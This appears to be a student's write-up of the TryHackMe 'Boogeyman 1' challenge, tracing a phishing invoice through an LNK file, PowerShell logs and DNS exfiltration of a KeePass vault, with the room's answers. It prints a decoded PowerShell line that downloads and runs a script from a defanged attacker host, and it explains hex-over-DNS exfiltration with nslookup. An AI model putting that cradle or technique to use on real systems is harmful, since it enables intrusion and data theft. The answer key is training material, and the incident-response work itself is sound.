<!-- viz:banner -->
<p align="center">
  <img src="../../../../../assets/banners/tryhackme-modules-soc-level-1-14-capstone-challenges-02-boogeyman-1.svg" alt="Boogeyman 1 banner" width="100%">
</p>
<!-- /viz:banner -->

# TryHackMe Room: Boogeyman 1

**Path:** SOC Level 1  
**Module Type:** Challenge + Practical (Phishing to Exfiltration)  
**Difficulty:** Intermediate  
**Status:** Completed  

<!-- viz:icons -->
<p align="center">
  <a href="https://tryhackme.com/room/boogeyman1"><img src="https://cdn-images.tryhackme.com/room-icons/5deeb1b1d851a202791d199d56778720.png" width="110" alt="Boogeyman 1 room icon"></a>
</p>
<p align="center">
  <a href="https://tryhackme.com/room/boogeyman1"><img src="https://img.shields.io/badge/TryHackMe-Open%20room-c11111?style=for-the-badge" alt="TryHackMe: Open room"></a>
  <img src="https://img.shields.io/badge/Difficulty-Medium-d97706?style=for-the-badge" alt="Difficulty: Medium">
</p>
<!-- /viz:icons -->

---

# Summary

A finance employee at **Quick Logistics LLC** opens a fake invoice. The investigation uses the email, PowerShell logs and a packet capture.

It covers:

- Email header analysis
- LNK payloads
- PowerShell log analysis with `jq`
- DNS exfiltration

> One invoice led to a password vault **leaving over DNS**

Attacker domains are defanged. The recovered password and card number are redacted.

---

# Rooms in This Module

| Order | Section | Primary Focus | Status |
|------|--------|--------------|--------|
| 1 | Introduction | Artefacts and tools | ✔ |
| 2 | Email Analysis | Headers and attachment | ✔ |
| 3 | Endpoint Security | PowerShell logs | ✔ |
| 4 | Network Traffic Analysis | Exfiltration | ✔ |

---

# Key Concepts Covered

- Look-alike domains
- Third party mail relays
- Encoded LNK arguments
- Hex over DNS

---

<!-- viz:diagram -->
# At a Glance

```mermaid
flowchart LR
    n0("Phishing email")
    n1("LNK with encoded command")
    n2("Host enumeration")
    n3("Data exfiltrated as hex over DNS")
    n0 --> n1
    n1 --> n2
    n2 --> n3
    classDef c0 fill:#8250df,stroke:#4c2889,stroke-width:2px,color:#ffffff
    classDef c1 fill:#1f6feb,stroke:#0b3d91,stroke-width:2px,color:#ffffff
    classDef c2 fill:#0e8a8a,stroke:#075e5e,stroke-width:2px,color:#ffffff
    classDef c3 fill:#2ea44f,stroke:#165c2b,stroke-width:2px,color:#ffffff
    classDef c4 fill:#bf8700,stroke:#7d5800,stroke-width:2px,color:#ffffff
    classDef c5 fill:#d1242f,stroke:#82071e,stroke-width:2px,color:#ffffff
    class n0 c0
    class n1 c2
    class n2 c3
    class n3 c5
```

```mermaid
%%{init: {"theme": "base", "themeVariables": {"git0": "#111827", "gitBranchLabel0": "#ffffff", "cScale0": "#6d28d9", "cScaleLabel0": "#ffffff", "cScaleInv0": "#6d28d9", "cScale1": "#1d4ed8", "cScaleLabel1": "#ffffff", "cScaleInv1": "#1d4ed8", "cScale2": "#0f766e", "cScaleLabel2": "#ffffff", "cScaleInv2": "#0f766e", "cScale3": "#15803d", "cScaleLabel3": "#ffffff", "cScaleInv3": "#15803d", "cScale4": "#a16207", "cScaleLabel4": "#ffffff", "cScaleInv4": "#a16207", "cScale5": "#c2410c", "cScaleLabel5": "#ffffff", "cScaleInv5": "#c2410c", "cScale6": "#b91c1c", "cScaleLabel6": "#ffffff", "cScaleInv6": "#b91c1c", "cScale7": "#be185d", "cScaleLabel7": "#ffffff", "cScaleInv7": "#be185d", "cScale8": "#7e22ce", "cScaleLabel8": "#ffffff", "cScaleInv8": "#7e22ce", "cScale9": "#4338ca", "cScaleLabel9": "#ffffff", "cScaleInv9": "#4338ca", "cScale10": "#0369a1", "cScaleLabel10": "#ffffff", "cScaleInv10": "#0369a1", "cScale11": "#4d7c0f", "cScaleLabel11": "#ffffff", "cScaleInv11": "#4d7c0f"}}}%%
mindmap
  root((Boogeyman 1))
    Introduction
      Artefacts and tools
    Email Analysis
      Headers and attachment
    Endpoint Security
      PowerShell logs
    Network Traffic Analysis
      Exfiltration
```

---
<!-- /viz:diagram -->

# Room Notes & Task Breakdown

Artefacts in `/home/ubuntu/Desktop/artefacts`: `dump.eml`, `powershell.json`, `capture.pcapng`.

---

## Task 2: Email Analysis

**Room Objective:**  
Analyse the phishing email and its attachment.

---

### Key Learning

- Headers identify the sender, the LNK identifies the intent
- Check relay and signing headers
- Extract the attachment safely

---

```bash
lnkparse <file>.lnk
```

Open the EML in Thunderbird or decode the attachment manually, then extract the protected archive.

---

The password in the mail body is a deliberate way to stop gateways opening the archive.

---

### Q1: What email address sent the phishing email?

`agriffin@bpakcaging[.]xyz`

> [!NOTE]
> **Explanation:**  
> The domain misspells "packaging", imitating the real partner.

---

### Q2: What is the victim's email address?

`julianne.westcott@hotmail.com`

> [!NOTE]
> **Explanation:**  
> Recipient in the headers.

---

### Q3: What third party mail relay was used?

`elasticemail`

> [!NOTE]
> **Explanation:**  
> Shown in the DKIM-Signature and List-Unsubscribe headers.

---

### Q4: What is the name of the file inside the encrypted attachment?

`Invoice_20230103.lnk`

> [!NOTE]
> **Explanation:**  
> A shortcut posing as an invoice.

---

### Q5: What is the password of the attachment?

`Invoice2023!`

> [!NOTE]
> **Explanation:**  
> Supplied to the victim in the email, which also hides the content from scanners.

---

### Q6: What is the encoded payload in the Command Line Arguments field?

The encoded string is left out so this file does not carry a live payload. Decoded (UTF-16, Base64):

```text
iex (new-object net.webclient).downloadstring('hxxp://files[.]bpakcaging[.]xyz/update')
```

> [!NOTE]
> **Explanation:**  
> Downloads a script and runs it in memory.

---

### Insight

> [!TIP]
> A password protected invoice is a warning in itself

---

### Common Struggles

> [!WARNING]
> - Not extracting the LNK before reading its arguments

---

## Task 3: Endpoint Security

**Room Objective:**  
Follow the activity in the PowerShell logs.

---

### Key Learning

- Script block logs show the attacker's commands in order
- Parse JSON with `jq`
- Note each downloaded tool

---

```bash
cat powershell.json | jq -s -c 'sort_by(.Timestamp) | .[]'
cat powershell.json | jq '{ScriptBlockText}'
```

Sorting by time first makes the sequence readable.

---

Sorted by time they read as a session: download a tool, survey the host, open the notes database, take the password vault.

---

### Q1: What domains were used for file hosting and C2?

`cdn[.]bpakcaging[.]xyz,files[.]bpakcaging[.]xyz`

> [!NOTE]
> **Explanation:**  
> Both appear in the script blocks.

---

### Q2: What enumeration tool was downloaded?

`seatbelt`

> [!NOTE]
> **Explanation:**  
> A host survey tool.

---

### Q3: What file was accessed with sq3.exe?

`C:\\Users\\j.westcott\\AppData\\Local\\Packages\\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\\LocalState\\plum.sqlite`

> [!NOTE]
> **Explanation:**  
> A SQLite database, with backslashes escaped as the question asks.

---

### Q4: What software uses this file?

`Microsoft Sticky Notes`

> [!NOTE]
> **Explanation:**  
> Shown by the package path. Users often keep passwords in notes.

---

### Q5: What is the name of the exfiltrated file?

`protected_data.kdbx`

> [!NOTE]
> **Explanation:**  
> From the exfiltration commands.

---

### Q6: What type of file uses the .kdbx extension?

`keepass`

> [!NOTE]
> **Explanation:**  
> A KeePass password database.

---

### Q7: What encoding was used during exfiltration?

`hex`

> [!NOTE]
> **Explanation:**  
> The file is converted so it fits in DNS names.

---

### Q8: What tool was used for exfiltration?

`nslookup`

> [!NOTE]
> **Explanation:**  
> Each query carries a chunk of data.

---

### Insight

> [!TIP]
> The commands explain what the packets will contain

---

### Common Struggles

> [!WARNING]
> - Reading events out of order

---

## Task 4: Network Traffic Analysis

**Room Objective:**  
Confirm the impact from the capture.

---

### Key Learning

- Rebuild what left from DNS queries
- DNS queries carry hex chunks
- The recovered file confirms impact

---

Follow HTTP streams for commands and output, and collect the DNS query names to rebuild the file.

```bash
tshark -r capture.pcapng -Y "dns.qry.name contains bpakcaging" -T fields -e dns.qry.name
```

---

### Q1: What software hosts the attacker's file server?

`python`

> [!NOTE]
> **Explanation:**  
> Shown in the server response header.

---

### Q2: What HTTP method returns the command output to the C2?

`POST`

> [!NOTE]
> **Explanation:**  
> Output is sent in the request body.

---

### Q3: What protocol was used for exfiltration?

`dns`

> [!NOTE]
> **Explanation:**  
> Matches the `nslookup` commands.

---

### Q4: What is the password of the exfiltrated file?

`[redacted]`

> [!NOTE]
> **Explanation:**  
> Found in the earlier command output that read the notes database.

---

### Q5: What credit card number is stored in the file?

`[redacted]`

> [!NOTE]
> **Explanation:**  
> Read after rebuilding the database and opening it with the password.

---

### Insight

> [!TIP]
> A strong vault password gave no protection once it was written in a sticky note

---

### Common Struggles

> [!WARNING]
> - Reading the JSON logs unsorted
> - Rebuilding the file with duplicated or missing DNS chunks
> - Forgetting the attachment is encoded as UTF-16

---

# Tools / Technologies Introduced

- Thunderbird, LNKParse3
- jq, Wireshark, Tshark

---

# Investigation Cheat Sheet

| Artefact | Answers |
|---------|---------|
| EML | Who sent what |
| LNK | What would run |
| PowerShell logs | What did run |
| PCAP | What left |

---

# Reflection

Moving from email to host to network showed the full impact, not only the infection.

> **Phish → Execute → Collect → Exfiltrate**

### From a SOC / DFIR POV

> [!IMPORTANT]
> - Treat every credential in the vault and the card as exposed
> - Search other finance mailboxes for the same message
> - Monitor DNS for long, repetitive query names
